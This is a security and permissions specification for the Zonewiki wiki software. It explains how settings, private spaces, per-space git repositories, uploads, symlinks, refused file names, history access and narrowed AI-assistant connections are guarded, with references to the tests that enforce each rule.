Tests: `tests/test_setup.py`, the `TestSetup…` and `TestGate…` tests in `go/internal/web/gates_test.go`, `test_a_wiki_without_a_login_asks_for_one_first` and `test_a_wiki_on_localhost_asks_for_its_first_user_too` in `tests/e2e/test_security.py`.

## The settings file and Zonewiki's folders

### The settings file is never shown

The settings file `.zone/config` holds password hashes and MCP tokens, the tokens only as SHA-256 hashes (`TokenMatches`).

- **Out of git**, with the rest of `.zone/` and the session key above all, also before a new wiki's first commit (Kept out of git in `docs/spec/users.md`).
  Zonewiki won't start where the wiki is named or its history has users but the settings name none (the file missing, as in a clone, or emptied; an old `no-login` changes nothing) (Settings that name no user in `docs/spec/users.md`).
- **Never shown**: `CanSeePath` is false for `.zone/`, and `SafePath` refuses it to every page route.
  `.zone/` also holds the editor's texts left in conflict (`.zone/drafts/<user>/`), shown only to their user in their editor: no history view, uncommitted list or MCP tool shows them;
  and the changes assistants proposed to guides (`.zone/guide-proposals/<user>/`), shown only to who may confirm them, escaped and whole (Confirming it in the browser in `docs/spec/users.md`).
- **Owner-only**: `zonewiki user`, `zonewiki config` and the Users tab write it 0600, and Zonewiki logs a warning when others may read it.
- **A broken edit changes nothing**: a reload with an error keeps the settings from before, so it neither locks everyone out nor opens the wiki; so does removing the file while Zonewiki runs (Reloading in `docs/spec/users.md`).
  `GET /api/health` (no login, for the healthcheck) then answers 503.
  It gives the error, which never repeats a password or token, only to someone signed in on a named wiki, since it may name users; otherwise, and to everyone before the naming, it points to the log.
- **A change takes effect at once**: a space closed, a member taken off or given a lesser role, a user disabled or removed, and every other change made in Zonewiki is in effect before its page answers; one made by a command or by hand, when Zonewiki next looks at the files (at most once a second, as a request comes; a look waits while another reads the stores again or a space is being deleted for good).
  A change that a save on the host wrote over in that moment isn't said done (which look again: A change saved over in `docs/spec/users.md`).
  A request running across the change may see both sets of settings: what it reads is asked of the set in effect at each check, and what it writes must be allowed by the set it was let in under and by the one in effect (`UnderBoth` in `go/internal/access/access.go`), so it never writes what either refuses.
  Every question a write asks of the settings asks so (`Writes`, and so `CanWrite`, `MayWriteTasksAt` and the task store's `MayWrite`; `ChangesNothing`, `CapRefused`, the guides' `GuideRefused`, `ManagesSpace` and whether the space has ended, owning a space's tasks and lists (`OwnsTasksAt`: managing a list, deleting another's task or comment for good), reopening a space, making a space or a group, managing or leaving a group, asking to join a space, the admin's routes: `AdminWrites`); `TestAWriteIsAskedUnderBothSettings` holds each to it, and where the two are one set, the usual case, it is asked once.
  A refusal says why in the words of the set that refuses (`WriteRefused`), but where the change takes them off the place, in those of the set they were let in under (that they read it alone, not that a space they were taken off has ended); where it disables or removes their account, only that the account is gone, naming no space.
  So a role raised or a member added writes from their next request on, not in one that began before.
  A token or connection is asked again while its call or upload runs, as each call of a batch starts and under the page lock (`askedAgain` in `go/internal/web/mcpfilesweb.go`), and what it writes must be allowed by the set it was last asked under and by the one in effect:
  replaced, ended or given less meanwhile, it writes nothing it couldn't write now, and a role raised counts from the next asking on (How reloading works in `docs/spec/users.md`; what stays open is in its table).
  An admin is asked for twice: as the request comes in (`adminOnly`), and again as its change is made (`ChangeAsAdmin`, and `WhileAdmin` for invite and reset links), after the request's body, which may come slowly, is read.
  The second time the settings file itself is asked too, which may hold a change not yet in effect; who was disabled, removed or demoted meanwhile changes nothing and gets the same 404 (`TestAnAdminNoMoreChangesNothing`), also for a form that is refused or changes nothing, whose answer could tell what there is (`TestAnAdminNoMoreIsToldNothing`), and in place of the admin pages, which ask again as they are shown.
  Who was removed or disabled meanwhile reads nothing more in it, the main space and their own place neither (`accountLost`).
  What was already being sent, a download or a clone, runs to its end (when a clone is judged: Judged before anything is sent, below).
  What a route that needs no login writes (`authExempt`: the login, setup, sign-up, a welcome link, OAuth's open calls) is judged again as it is written (a welcome link still there and its maker still an admin, sign-up still on, an OAuth connection's user still in the settings in effect), so a change made while its form was on the way lets no one in.

### Each space is its own repository

In format 4 each space is a folder at the wiki's top with a git repository of its own (`main/`, `dev/`, `~/alice/home/`; Layout in `docs/spec/deployment.md`).
The wiki's root is no repository: a start refuses a `.git` there, and so does `--init`, since a repository at the root would hold every space's files and give them all one history.
What a space's repository holds is read by that space's readers, and no other repository holds its files, so a history call asks one space's repository, never a root one.

Zonewiki runs git only in a repository it made (A repository per space in `docs/spec/deployment.md`).
`.zone/repos` lists them, each with its first commit where known; a folder opens as a space only where the settings list the space and `.zone/repos` lists its `.git`.
A `.git` nobody listed (one put there by hand, one cloned in, a `.git` inside an imported or unpacked folder) opens no space: no git runs in it, so its hooks, config and attributes are never read, nothing is made over it, and every read and write there fails (`TestAStoreThatCantBeToldIsClosed`).
Only at the place of a space on the list whose own folder is gone, or was never put there (its making cut off), git looks at the `.git` that came there, to tell whether it holds the space's first commit; nothing its config or hooks name runs (`TestFinishTempsForeignAtThePlace`, `TestALostStoreRunsNothingOfAnothersRepository`), and one that lacks the commit opens nothing.
The way to give such a repository to a space is `zonewiki space adopt SOURCE SPACE`, which reads it outside the wiki's folder.
Its writers are the maker of a space's repository (together with the space), the start, `--init`, an import and `zonewiki space adopt`, each listing only a repository it made itself: `--init` lists `main/.git` right after it makes it, under the same settings lock, and refuses a `main/.git` it finds unlisted, even one whose first commit names Zonewiki (anyone can write such a commit), or one that appears while it waits for its answer, so a folder handed to `--init` gives none of its own histories a space, unless it comes with a `.zone/repos` that lists `main`: that list is trusted as the wiki's own state (a stopped `--init`'s), as a `.zone/repos` in any wiki's folder is, and its `main/.git` becomes main's.
The list trusts the folder at a listed key, not the repository in it: an admin who replaces the `.git` of a listed space's folder by hand gives that repository the space's readers, its history read as that space's by whoever may read that space, and has Zonewiki run git in it, so its config (a filter driver, A repository's filters and config, below) reaches those runs.
That is the admin's own doing on the host, who already holds every file, as editing the settings by hand changes who reads what.
A list that is unreadable or malformed refuses the scan and every making of a repository, so a damaged list never opens a repository.

### Zonewiki's own folders are not served

`.zone/` (the session key, the settings file, the semantic cache), `.git/`, `_tasks/` and every other folder starting with `_` or `.` hold no pages.
`SafePath()` refuses slugs in them, so no page route reads or writes there (Routes in `docs/spec/routes.md`).

Uploads are served only from an `_assets/` folder, by name, and the client code only from `public/`:

| Path | The same file's older address | Served to |
|------|-------------------------------|-----------|
| `/uploads/main/<filename>` | `/_assets/<filename>` | Who is in the main space (a public wiki's visitors too) |
| `/uploads/~<user>/<filename>` (`~` as written or `%7E`) | `/spaces/~<user>/_assets/<filename>` | That user |
| `/uploads/~<user>/<name>/<filename>` (a private space's) | `/spaces/~<user>/<name>/_assets/<filename>` | That user |
| `/uploads/<space>/<filename>` | `/spaces/<space>/_assets/<filename>` | The space's members |
| `/uploads/_tasks/<task id>/<filename>` | `/_tasks/files/<task id>/_assets/<filename>` | Whoever sees the task (the file kept in its space's folder) |
| `/uploads/_tasks/<task id>@<space>/<filename>` | none | Whoever sees the task of that id in that space |

Both addresses are read by one parser and asked one question, who sees the place (`serveUpload`); anyone else signed in, or with a right token, gets the 404 of a file that isn't there. Without either the login gate answers first: the login page, or a 401 to a wrong token.

An upload is sent with `Cache-Control: private, no-cache` (`serveUploadFile`): a browser keeps it but asks again each time it shows it, so the server says who sees it each time (a 304 only to them).
A task's file goes by an `ETag` alone, with no `Last-Modified`: its address is another file to another reader (A task's files in `docs/spec/tasks.md`).
Without that, its time (`Last-Modified`) would let the browser show it from its cache to whoever signs in next on it, or to its user after they left the space.
So sharing mode is asked each time too: who sees a file not for sharing gets it as a part of a page alone (Files not for sharing in `docs/spec/navigation.md`).

### A page is the file its name says

What a route or tool opens for a page is the file its slug names and no other.
So the place that was judged (`PlaceOf`: whose it is) is the place of the file that is read or written.
Every door asks the name's rules, which ask nothing of the disk (`SafeSlug`), and the store's judgement of the path (`SafePath`, `PageNamed`): where either refuses, it stays shut.
How: Pages and files by name in a store in `docs/spec/deployment.md`.

**A symlink is no page.**
A link made on the host, to a file or a folder, inside the wiki or out of it, is in no list and no search, opens nothing, and nothing writes through it (400).
So a shared name linking to another user's private page, or to a file outside the wiki, shows nothing of it.
A space's folder that is a link, or lies past one, fails every read and write there.
A path whose links can't be followed opens nothing either, never the path as asked, and sharing mode hides its page.
The wiki's own folder may be a symlink: Zonewiki follows it once, at start.

**A look that fails is an error, never "not there".**
Else a new page would be written over one that is there.
A page whose file can't be looked at (a folder in its place, no permission, a link that leads to itself, a failed read) is neither there nor missing.
A name through a file (`/page/<file>/x`) is no page: not there.

**What can't be read is told only to who sees its place.**
Visibility is asked first: anyone else gets "No page", and nothing tells them that a space is broken, nor does a link or name no store can look up (too long, a loop, another case).
A part that failed is unknown, never empty; a space that can't be listed takes no other's pages out of a list, and what is completed for one asker goes in no cache others share.
In a listed space whose repository isn't made yet, or that is closed (A repository per space in `docs/spec/deployment.md`), no page has a name: an error, not "no page", told the same way (`NameUnjudged`).
A space on no list keeps no name; a registry that can't judge is a refusal, never a listing.

**A listing of the pages** skips an entry it can't read (a page's name on something that is no file, a folder below the top that can't be listed) and gives the rest, which the views and the search show; the log names each once a run.
One that fails as a whole (the request ended, the wiki's folder can't be read) is an error, and nothing kept across requests takes it.
What decides on the whole of a folder takes a skipped entry as an error.

| Door | Where something can't be read |
|---|---|
| A page's view, preview, editor, history, versions and changes, a tick, a home, Append to page, the tools | An error; no empty editor, no home made anew, no new page over it (`write_page`) |
| The forms New page and Import, asked for in a space or folder, and a folder's view | While a space's file that may say a place is the asker's can't be read: an error, the same for that place and one that isn't there, never the form with another; their POST says that nothing was changed. In a space they see that can't be listed: an error for any folder not found there. A folder in sharing mode: always "No such page" |
| In a view: Links to, paste hint, breadcrumb, last change; the example pages offered | Shows less |
| A create, a restore, a rename onto the name, a commit of uncommitted text | Stops before anything is written, with the error to who may write there |
| Any write of a page whose folder is a file | "a file is where a folder on its way would be" to who may write there; to anyone else the answer of any place they can't write |
| The whole listing failed: the search, `/api/pages-list`, a page's view, a list's Backlinks, `list_pages` | An error, never a wiki without pages |
| A space that can't be listed: the search, `list_pages`, the search modal's list, backlinks, the editor's page names, Deleted Pages | An error to who sees it |
| An export of tasks | No file but an error to who sees the space whose lists or tasks can't be read, never one that lacks them; to anyone else the export of a whole wiki. Where a space's own file can't be read, who is in it isn't known: the error to everyone, but for lists that were found (a private space's: to its user alone) |
| The tools that check links | No link into a space that can't be listed is called dead; who sees the space is told that a part couldn't be read |
| The folders with guides, the pages counted on Spaces, a new space's import link | Of that part no guides, and who sees it is told that one couldn't be read; no count, never 0; no link. What writes or judges names never asks these |
| `grep_wiki`, a tag's rename (they read only the spaces the asker sees) | Refused over a folder that can't be listed, at any depth; an entry that is no page is logged and passed over. Over a page whose text can't be read the rename is refused; the grep says so beside its other hits |
| A rename that rewrites the pages naming a list | Refused where a space the name follows into, a folder in it or a page's text there can't be read |
| A folder's move; a name given out | Moves nothing; the folder is never taken for empty |
| An upload (an unreadable folder, a link on the way) | 404 and a line in the log, from `read_file` the error; a move is refused, nothing is written there |

**A name the file system would read as another is refused**:

- a `\` (a folder's end on Windows),
- a folder or page name ending in `.` or a space (which Windows drops),
- a `:` in a folder's or page's name (on Windows a stream inside another file, which git can't check out there),
- one of Windows' device names as a folder's or page's name: `con`, `prn`, `aux`, `nul`, `com0`–`com9`, `lpt0`–`lpt9`, `conin$`, `conout$`, in any case, alone or before a dot (`nul.old`), as a write to one would be lost,
- a short 8.3 name, or a case by which the file system would find another folder.

Zonewiki refuses these on every system: a wiki is plain files, copied, synced and cloned, and a page that one system can't store is no page.
For a `:` and a device's name, which a person may type (a page called "Aux"), the answer says why and to pick another name (`NameRefused`), in the browser and to an assistant; for a `~` outside the users' folder, where a personal space's pages are, of the name alone.

A name the store's rules refuse (a first folder `lost+found`, a `.git` part, a name longer than a file's may be) opens nothing either: such a page, made by hand on the disk, is not read, written or shown, and sharing mode hides it.

**A space's folder is read only as spelled**: lower-case letters, digits and `-`, so `DEV/x`, `~/Alice/home/x` and `ſhed/x` are no one's (`place.StoreOf`).
A name that differs in case alone from a taken one is taken all the same, as a case-insensitive volume would keep the two in one folder (`SpaceNameTaken`, `FolderLies`).
`spaces` and `private` are no space's folder, so what lies under them at the wiki's top is no one's, and so is `groups/` while no space has that name; `main/private/` and `main/groups/` are main-space folders as any other (The history from before spaces/, below).

**An upload likewise**: every door to one asks `UploadPath` for its file, and reads it through the store.
Its name is one plain part: no `/`, no `\`, no dot file, no end in `.` or a space, no device's name (`nul.png`); a `:` it may have, as screenshots are named by the time and no system Zonewiki runs on minds it.
One reached through a symlink (the file, or the `_assets/` folder) is none: no door serves it, reads it or writes through it.
A closed space, or one whose file can't be read, has no upload: every name is answered as one no file has, to its members and owners too (`TasksClosed`; A space closed in `docs/spec/spaces.md`).

## The permission model

### Private pages and tasks

Another user's private pages and tasks (`~/<user>/`, tasks in `~/<user>/home/_tasks/`, `docs/spec/users.md`) are left out of every list, count and search.
Opened directly they are 404, also when they don't exist (`refusePage`; an unknown task id likewise), so nothing tells what is in someone's folder.

The rules are in `go/internal/access` alone: `CanSee` and `CanWrite` in `access.go`, `CanSeeTask` in `taskaccess.go`, `CanSeePath` in `seenpaths.go`, with `CanSeeInHistory` for what reads the past alone.
Each asks the place of what is asked for (`Place`: the main space's (`main/`), the wiki's guide, a user's, a made space's (`<name>/`, a group's folder among them), a task's files, no one's): who sees what is kept there (`Sees`), and who writes there (`Writes`).
Who sees a place is who is in it, and that is one question, `Member(place, asker)`, asked of the place's member list (`Members`).
The main space's list is its file's, `.zone/spaces/main` (The main space's member list in `docs/spec/users.md`), and with no file, or one that can't be read, it is empty, never everyone's; a wiki not named yet lets no one in before its naming, whatever a file a failed naming left behind says.
The wiki's guide's is fixed: every user reads, admins write; a user's that user, who owns it; a made space's is its file's, `.zone/spaces/<name>` (A space's member list in `docs/spec/users.md`), and with no file, or one that can't be read, it is empty; no one's is empty, so no one is in it.
An entry of a list is everyone, a user, a group or the admins, each with a role, and the asker is in the place when an entry takes them in: the main space's everyone any asker (a visitor, and Zonewiki itself, which has no name), a made space's every user who has an account (never a visitor), a user the asker of that name, a group who is in it (`MemberOf`, by way of the groups it is made of too, and not disabled), the admins whoever has the admin role; in the main space and a made space no one whose account is disabled or waits for approval, whatever names them.
The wiki's guide takes in a visitor and Zonewiki itself where the main space does, to read alone (`AsReader`).
An entry of the role reads takes its people in to read alone (`AsReader`): they see what a member sees and write nothing there, unless another entry takes them in to write, as the highest role wins.
An entry that can't be read takes in no one; an entry that names no user and no group counts for no one.

#### Entries that name no one

A list names users and groups by their names, and a name that comes to be must not inherit an entry left naming it.
So every change of the settings file Zonewiki writes (`saveConfig`: the browser's doors, sign-up, an approval, the commands) carries what it does to a name into every space's list, under the settings file's lock: a user or group it makes, or a user it approves, has every entry already naming it taken out before the file is written, in a space's file that can't be read too, and the file isn't written if that can't be done; a user removed or a group ended has its entries taken out right after, and a group renamed has its new name written beside the old before the write and the old one taken out after, all under one hold of that lock, so a stop between takes nobody out and lets nobody in; only an entry that is read gets the new name: one that isn't but names the old one is taken out, never made into one that is (Entries that name no one in `docs/spec/users.md`).
After the write a step that stops leaves an entry naming no one, which counts for no one and is taken out before that name is made again.
A settings file edited by hand and reloaded writes no list, so a user or group it makes takes over an entry left naming it: what a hand edit of the file says is the host's.
No new group may be called `private`, `main`, `everyone` or `admins`, nor a new user `everyone` or `admins`, as a list reads those as words (User names and The names no group has in `docs/spec/users.md`).
A task's files have no list of their own: who sees the task, the one in the space the place names (`Place.Copy`), is in the place of its files (`SeesTaskCopy`), as they are in the task's place (`listedAs`), so nobody reads or writes the files of a closed space's tasks; by a path, a task's file in a space's folder is seen by who sees the task of the id in that very space now, no one's in a folder whose space has none, and in the history by who is in the space of that folder, whether or not they see the task, every version alike: under the main space's `_tasks/files/` by its members, never by a visitor (`seesTaskFilesAt`, `seesTaskFilesPast`).
Its answer says as what (`membership`: `NotIn`, `AsReader` (the wiki's guide), `AsMember` or `AsOwner`, the highest role of the entries that take the asker in), and a door asks through `Sees`, `Own` or `Theirs`, which ask it; an owner writes the space's guides (`writesGuide`), manages every list in it and deletes anyone's task or comment there for good (`OwnsTasksAt`), and manages the space itself, its member list, title and end (`ManagesSpace`; Managing a space in `docs/spec/spaces.md`).
What lists, searches or reads the history asks `Finds`: who sees the place, and for the wiki's guide who is in the main space too, as the guide lies in its folder.
A made space's list is a lookup: the settings in effect carry each space's entries by a user's name and by a group (`spaceBook`, made when a file changes), so who is in it costs a lookup for the asker's name and one for each of their groups, and the spaces an asker is in (`SpacePlaces`) are found by the lookups of which spaces name them, their groups, everyone or admins: no request walks the users, the groups or the spaces to say who sees a page.
What a connection was given less than its user sees (Who asks is an asker, below) is applied in that function, to the place before its list is read, and decides in no other.
On it are built the made spaces an asker is in (`SpacePlaces`; `SpacesFor` for their names, where a name is shown), whether their own private place is there for them (`HasPrivate`, `LacksPrivate`), which owners' task files the store reads for them (its hook `Places`: `taskPlaces`, all of it under the one set of settings the request runs under; it says too whether a place of theirs may be missing, as a file that would say so can't be read), and a place's people (`PlaceSeers`: the users who can sign in and are in it, each asked as themselves; `losers`, `ListMembers`).
A place's people, a group's people and the users who can sign in are worked out once for each set of settings and kept on them (`settingsPeople` in `go/internal/people/membership.go`), each place's the first time it is asked: the settings are never changed once made, and a reload, a change of a space's file, a user disabled or a group's people changed are new settings, with nothing worked out yet, so what is kept can't answer for data it wasn't made of.
Nothing of it is on disk, and a member list that can't be read takes in no one there too.
Who is in a group is another question: the settings' fact about people, asked by a name (`MemberOf`, `GroupsOf`, `GroupMembers` in `go/internal/people/users.go`), which knows no connection.
A user whose connection was given less is still a member of their groups, and is told, mailed and given tasks as one; that fact is never asked to decide which page, task or list an asker sees.
The Groups page (`go/internal/web/groupsweb.go`) shows its own parts by it (a group's people, and the spaces naming the group that the person is in, each asked of the space's list), to the person signed in by a session; no connection's token reaches it.
Whether every reader of one place sees another (`Within`) is a third: it goes by how groups are made (`groupIn`), not by who is in them now, and a user's place is within a made space while its list takes that user in by name, by a group they are in, as an admin or as a user.
It is asked of the two member lists, whatever their roles: every entry of the one is covered by an entry of the other.
The main space's everyone covers every entry; a made space's everyone every entry but the main space's everyone, which also takes in visitors and Zonewiki itself, so a main space with everyone is within no made space; the admins themselves and a user while that user is an admin; a group itself, the groups it is made of and a user while that user is in it; a user only themselves.
Every place, no one's and a task's files too, is within a main space whose list has everyone; short of that, no one's and a space whose list is empty (an empty list) and a task's files (no list) are within no place, and no place is within them, but that the main space and a made space are each within themselves.
A place nobody named is no one's: `Place`'s zero value (`Place{}`, a variable or a field left unset, a key a map doesn't have) is seen by no one, is not shared and keeps no uploads, so code that forgets to say whose something is shows it to nobody.
What is everyone's says so, with `Everyone()` (`TestAPlaceNobodyNamedIsNoOnes`).
In the server's Go code a place's kind and its name (`Place.Kind`, `Place.Name`, `OfUser` …) are read in three files of the access code alone: `go/internal/access/place.go` with package place, `go/internal/place` (what a place is), `go/internal/access/membership.go` (who is in one) and `go/internal/access/placewords.go` (how a place is said and shown); `go/internal/access/access.go`, which decides who may see and change what, asks the place as any other code does (the templates and the browser's code draw the marks themselves).
Code elsewhere asks the place what it wants to know: whether it is everyone's, one user's or a group's members' (`Place.Shared`, `Place.Personal`, `Place.ForMembers`), who sees it (`Sees`, `Own`, `Theirs`, `Within`),
where it keeps its pages, its home page, its uploads and its search index (`Place.Folder`, `Home`, `Uploads`; `Place.IndexName`),
who made a change found there unseen, whose lists a page there names, and which of the tasks a page names every reader of it sees (`Place.Author`, `Place.ListsOwner`, `EveryReaderAsk`).
It says a place in words or marks with a function of `go/internal/access/placewords.go` (`PlaceWho`, `PageSeenBy`, `WhoOpens`, `PlaceName`, `PlaceSign`, `SignedText`, `PlaceMark`, `SpaceTitle`, `LinkMark`, `FolderLabel`, `PlaceCrumb`, `HomeText`, `NewFrom` for a link to a new page),
and hands it to the templates and the browser's code, which draw the marks themselves, as `MarkedAs` tells it.
What says whose a place is under a name of its own (`Place.Author`, `Place.ListsOwner`, `Place.IndexName`, `MarkedAs`, `PlaceName`, `NewFrom`) is listed wherever it is used outside the access code, so a use that reads the kind back from one is looked at.
A place comes from `PlaceOf(path)`, `PlaceAt(folder)` (a user's or a group's folder exactly as a route or a link spells it), `OwnerPlace(owner)`, `PlaceOfTask(id)` or `Everyone()`; outside the access code no `Place` is written out with its fields, or converted from a value of its fields' type (`TestAPlacesKindIsNamedInOnePlace`, `TestWhatAPlaceAnswers`).
What is told apart without a place is not held to this: a path's first folders (`InSpaceFolder`, where a refusal chooses its words for a group's folder or a user's), a task's or a list's owner (`Owner.Group`, `Owner.Personal`, `Task.Private`, `ListInfo.Private`, `ListInfo.Group`), and a link's `?from=` read back (`group:<name>`).
A task's or a list's owner is a type, `taskmodel.Owner` (`go/internal/taskmodel/owner.go`), which alone knows how an owner is written: outside that file an owner is made by its constructors and asked by its methods, never compared with a string or taken apart (the compiler, as its text is unexported, and `TestAnOwnerIsAskedNotSpelled` for its `String()`), and the place it is in is `OwnerPlace(owner)`'s to say.
Where a place is kept is said in `go/internal/access/place.go` and package place (`go/internal/place`): in the server's Go code no place's folder (`~/<user>/home`, `<group>`) is put together outside them, and a path into one starts from the folder it gives; the templates' texts and the browser's code spell the names themselves.
Code elsewhere asks for a place's folder (`Layout().Folder(p)`, `PrivateFolder`, `UserFolder(name)`, `SpaceFolder(name)`, which are folders, not places: whose a path is stays `PlaceOf`'s), asks whether a path is in a user's or a group's folder (`InUserFolder`, `InSpaceFolder`), and asks for the name of the folder of them all where it lists it whole or names it in a message (`SpacesFolder()`);
the task store is told where an owner's files are (`OwnerFolder`, `FolderOwner`), and a pattern that spells such a path (an upload's link, a note's name, a commit message's path) is defined in `go/internal/access/place.go` (`TestTheKeptFoldersAreBuiltInOnePlace`); what `go/internal/access/place.go` says doesn't depend on who asks, so nothing in it takes an asker (`TestAPlaceIsWhatItIsWhoeverAsks`).
The routes are spelled where they are registered (`/private`, `/groups/{group}`, `/spaces/{space}/_assets/{file}`), and so are the templates' links to them.
`tests/test_places.py` probes every route and MCP tool for leaks, of a user's private place, (the probes that have to do with pages and files) of a group's folder and a made space, and of the main space narrowed and off, and fails for a new one that isn't probed.
Private is hidden inside Zonewiki, not encrypted: the files, the git history and a git remote hold everything.

### A typed name is judged for its asker

A name someone types (a page to read, write, rename into, relink from, name in a page field, a folder to move or import into, a home, a note, a watch, a space's target of Move to space…) is judged by `NameFor(asker, name)` in `go/internal/access/pagepaths.go`, in this order: whether it is a safe name at all (`SafeSlug`), whether the asker sees its place (`CanSee`), and only then whether the store keeps a page by that name (`PageNamed`); a folder is asked as `<folder>/page`.
Its answer is `NameRefused`, `NameUnseen`, `NameUnkept`, `NameUnjudged` or `NameKept`, and a door goes on only on `NameKept`.
`NameUnjudged` is given only to who sees the place, where the store couldn't be asked (a space's folder that can't be looked into, a store not opened): the door stays closed, but says that a part of the wiki couldn't be read, or that nothing was changed, never that the name is wrong or the page not there; a store's own no (a link or a file on the way) stays `NameUnkept` (`TestANameInASpaceThatCantBeReadIsUnjudgedToWhoSeesIt`).
So the store isn't asked about a name in a place the asker doesn't see: whether that place is made, merely listed, or not there at all gives the same answer, word for word, and leaves no folder behind on disk (`TestAWriteToAnUnseenPlaceIsRefusedAlike`, `TestWatchKeyOfAnUnseenPlaceIsNone`, `TestWatchesFolderOfAnUnseenPlaceIsNone`, `TestARelinkToAnUnseenPlaceIsRefusedAlike`, `TestAPageFieldOfAnUnseenPlaceIsTheNameAlone`; the store's test hook `Routed` fails a test that asks it).
A write into a folder in no space of the asker's says "that folder is in no space of yours", one sentence for a group's, another user's and a space not made.
On the web a door that answers a page by its name asks the gate in `refuseNamed` (`go/internal/web/pagesweb.go`): a place the asker doesn't see is 404, as no page at all, a name the rules or the store refuse is 400, and one the store couldn't be asked of is 500 in words (`nameUnread`: `MsgPartUnread` for a page asked for, `MsgNothingChanged` for a change, on which the editor keeps the text and tries again; `TestAPageThatCantBeReadIsSaidToWhoSeesItsSpace`); the page view, the editor and its save, a page's hash, preview and restore do, and the smaller doors (tell, a mention list, a preview's page, Changes' folder watch, a moved page's old name) go on only on `NameKept`. The menu's module of a page view is the wiki's for a place the asker doesn't see (`TestAnUnseenPlacesViewIsTheWikis`). `TestNoDoorTellsAMadeSpaceFromNone` asks every route by a user who sees none of the probe's places, and by alice signed in as her connection given the main space alone would be (a session isn't narrowed, the test asks the doors so), at each made, listed and absent one, and holds the answers equal in status, every header and the whole body.
Pages turns the gate's answer into a write's refusal in `nameRefusal` (for `NameUnjudged` the store's error, as a write that changed nothing: `NameUnread`), and the tools say "Nothing was done" with why in the log (`pagesUnlisted`); a watch kept from before can still be taken away (`UnwatchKey`), and nothing else is named for it.
Outside the access layer the store is asked of a page's or folder's name (`PageNamed`, `SafePath`, `PagePathKey`, `FolderUse`, `PageThere`, `PageLog`, `PageVersion`, `PageInStore`, `storage.Exists`) only where `TestANameIsJudgedForItsAsker` lists the function, with why: no asker and nothing shown by the answer alone, or after `NameFor`, `CanSee` or `CanWrite` of the same name.

### The history from before spaces/

What git holds in `private/<user>/` and `groups/<name>/`, where Zonewiki 0.7 kept a user's and a group's pages, is read as any main-space path: no user's or space's past, whatever the name (`HistoryPlaceOf` in `go/internal/access/place.go` is `PlaceOf`'s there).
What it holds in a space's folder is read by who is in that space now: in `<name>/` its member list, in `~/<user>/` that user (a connection's limits applied), each space's past in its own repository, and a path in it is read as spelled (`HistoryPlaceOf`), so one in another case is no one's.
Only the doors that read the past ask it, through one function, `CanSeeInHistory` (one answer for every version of a file, so it takes no commit: every version under the main space's `_tasks/files/` is read by its members, never by a visitor): a page's versions (`PageLog`), a version, a diff, Changes and the MCP tool `history` (`WikiChanges`), the names in a commit's message (`HideCommitNames`), Deleted Pages (`readsDeleted`) and a watched page's news.
Every door to what is on disk asks `CanSeePath`, which `PlaceOf` answers (`private/` and `groups/` are the main space's there too), and no one reads a page's past whom its place now refuses, deleted or not (`SeesPast` at a page's versions and in Deleted Pages; the other doors read no page's past wider than `PlaceOf`).
The past of a private space whose file is gone, or that is closed, is no one's, its user's neither: not in Changes, Deleted Pages, a page's versions or a clone, in the SQLite store too, which still holds it (`TestThePastOfAPrivateSpaceWithoutItsFileIsNobodysOnSQLiteToo`).
Restore and undo write, so they ask `CanWrite` and `CanSeePath`.
A name whose folder in `~/` (in formats 1 to 3 `spaces/~/`) the history holds is taken for a sign-up (`userNameHasHistory`), so no one is handed another's past.
That holds on every store: `HistoryHas` asks the store's own history (the SQLite store's versions too, never only whether a `.git` is there), and a history that can't answer takes the name (`go/internal/spaces/sqlitenames_test.go`, in the build with the tag `sqlitestore`).
A group's name is taken by no folder: a group has none, and what the history holds under a space's name is read by who is in that space now, which a new group is in only once a list names it (Entries that name no one, above).
Tests: `go/internal/content/history_layout_test.go`, `go/internal/content/spacespast_test.go`.

### Who asks is an asker

This section is for whoever changes Zonewiki's code.

A function that answers who may see or change something, or reads for someone, takes an **asker** (`Asker` in `go/internal/access/membership.go`, package `internal/asker`), not a name.
A request's asker is `userOf(r)` / `rq.User`: the user, with what an assistant's connection was given less.

| Narrower asker | The connection gets |
|----------------|---------------------|
| `Asker.NoPrivate` | Not the user's private place |
| `Asker.OnlySpaces` | Only some of the user's spaces, by name (the main space's `main`), or none |
| `Asker.ReadOnly` | Nothing written |
| `Asker.ByToken` | No shared guide written (the wiki's, a space's), nor a proposed change of one seen, confirmed or dismissed (every token's asker, one given everything too) |

**Name or asker.**
A function that only needs to know who someone is takes `Asker.Name`: a commit's author, whose folder, a settings lookup.
Where a name is written (JSON, a file, a message) it is the `Name`, never the asker.

**`AsUser(name)`** is the person with all they may.
It is for what Zonewiki asks about a user it knows by name (whom a task is given to, who gets a mail), never for a request.
`TestAskersAreMadeInFewPlaces` lists the functions that may call it and fails for `AsUser(user.Name)`.

**Whose a thing is** and who is in a place are answered in `go/internal/access/membership.go` alone, where one function answers (`Member`, The permission model above): through `Own`/`sees`/`theirs`, `CanSeeTask`, `CanSeeList`, `SpacePlaces` for the groups' places an asker is in, and `HasPrivate`/`LacksPrivate` for their own private place, as where something private would be made.
What a connection was given less than its user sees (`HasPrivate`, `HasSpace`) decides in `Member` and nowhere else, for the main space as for a made one;
`AdminAt`, what an admin may do at a space they aren't in, asks the same test (`limitReaches`), so an admin's connection manages and restores only the spaces it reaches.
Where a connection is made or shown, its limits are data: `Less.Asker` in `go/internal/access/grants.go` makes the asker from the grant, and `go/internal/web/oauth.go` and the Assistants page read and write the grant (`Less`), not the asker.
`TestAConnectionsLimitsDecideInOnePlace` counts every read of them, in `go/internal/access/membership.go` too, and lists the four functions that have one. One of them is outside the access code and asks only whether there is a limit at all, not what it reaches: `WatchesFolder`, where a person names any folder to watch and a connection given less only one it sees, asked for a watch set or ended and for one a folder's move would carry (Watching pages in `docs/spec/navigation.md`).
Code elsewhere never compares an owner with `user.Name` or asks the settings for an asker's groups (`TestWhatIsTheirsIsAskedInOnePlace`, a narrow regex: Guards in `docs/spec/testing.md`).
Outside `go/internal/access/membership.go` the settings are still asked who is in a group where the question is about people, not about what an asker sees: the Groups page and the `zonewiki group` commands (which read the settings handed to them), a group's people in words, and who of a page's readers is in a group.
An asker's spaces are still asked by their names (`SpacesFor`) where a name is all that is shown or kept: a form's choices, a menu, the spaces a connection can be given.
Where code outside the file that says it (the settings' group facts: `go/internal/access/membership.go`; a write asked of the user alone: `go/internal/access/access.go`; an asker's groups by name: those two and `go/internal/access/place.go`) asks one of these, it is on a list in `go/guards/access_guard_test.go`, and so is a use, outside the three files that read a place's kind, of a function that says whose a place is:
the lists are today's exceptions and only get shorter, and a new use of one of those names fails there;
a kept folder's path built outside `go/internal/access/place.go` and package place, or a place's kind named outside those, `go/internal/access/membership.go` and `go/internal/access/placewords.go`, is on no list, and fails.
